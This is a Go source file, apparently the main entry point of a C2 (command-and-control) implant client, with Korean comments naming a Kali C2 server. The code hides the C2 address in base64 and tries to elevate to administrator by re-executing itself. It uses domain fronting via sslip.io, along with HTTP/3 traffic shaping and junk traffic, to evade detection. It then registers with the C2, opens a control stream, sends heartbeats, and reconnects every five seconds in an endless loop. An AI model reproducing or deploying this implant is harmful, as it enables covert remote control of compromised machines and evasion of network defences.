package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"flag"
	"log"
	"net"
	"time"

	"rhkwp/protocol"
)

// C2 주소: 빌드 시 -ldflags "-X main.defaultServer=<base64>" 로 주입 (기본 192.168.204.128)
var defaultServer = "MTkyLjE2OC4yMDQuMTI4"

func serverAddr(v string) string {
	if b, err := base64.StdEncoding.DecodeString(v); err == nil {
		return string(b)
	}
	return v
}

// maskFromJSON: DefaultMask() 위에 -mask JSON 오버레이를 덮는다.
// 빠진 필드는 기본값을 유지하고, 잘못된 JSON은 fatal 플래그 오류로 처리한다.
func maskFromJSON(js string) (protocol.Mask, error) {
	m := protocol.DefaultMask()
	if js == "" {
		return m, nil
	}
	if err := json.Unmarshal([]byte(js), &m); err != nil {
		return m, err
	}
	return m, nil
}

func main() {
	remote := flag.String("server", serverAddr(defaultServer), "kali C2 주소")
	front := flag.String("front", "", "프런트 도메인 (기본: 서버 IP 기반 sslip.io)")
	var maskJSON string
	flag.StringVar(&maskJSON, "mask", "", "셰이핑 파라미터 JSON 오버라이드 (선택)")
	retried := flag.Bool("elevated", false, "내부용: 재실행 루프 방지")
	flag.Parse()
	if needsElevation(isElevated(), *retried) {
		if err := elevate(); err != nil {
			log.Printf("elevation failed, continuing unelevated: %v", err)
		} else {
			return // 관리자 인스턴스가 이어받음
		}
	}
	ip := net.ParseIP(*remote)
	if ip == nil {
		log.Fatalf("bad server ip: %s", *remote)
	}
	mask, err := maskFromJSON(maskJSON)
	if err != nil {
		log.Fatalf("bad -mask json: %v", err)
	}
	if *front == "" {
		if *front = protocol.FrontForIP(ip); *front == "" {
			log.Fatalf("프런트 도메인을 지정하세요: -front")
		}
	}
	base, err := protocol.BaseKey()
	if err != nil {
		log.Fatal(err)
	}
	ctx := context.Background()
	cfg := protocol.H3Config{
		Addr:  net.JoinHostPort(ip.String(), "443"),
		Front: *front,
		Mask:  mask,
	}
	c := &client{mask: mask}
	for {
		h3, sid, ciph, err := protocol.Connect(ctx, cfg, base, hostname())
		if err != nil {
			log.Printf("register: %v", err)
			time.Sleep(5 * time.Second)
			continue
		}
		ctl, err := h3.OpenBidi(ctx, "/v1/stream")
		if err != nil {
			_ = h3.Close()
			log.Printf("control stream: %v", err)
			time.Sleep(5 * time.Second)
			continue
		}
		c.mu.Lock()
		c.h3 = h3
		c.ctl = ctl
		c.sid = sid
		c.cipher = ciph
		c.mu.Unlock()
		stop := make(chan struct{})
		go c.beatLoop(stop)
		log.Printf("session %04x established", sid)
		c.junkTrain(ctx)
		err = c.loop()
		close(stop)
		_ = ctl.Close()
		_ = h3.Close()
		c.disconnect()
		log.Printf("disconnected (%v), re-register in 5s", err)
		// ponytail: 5s 고정 재접속
		time.Sleep(5 * time.Second)
	}
}
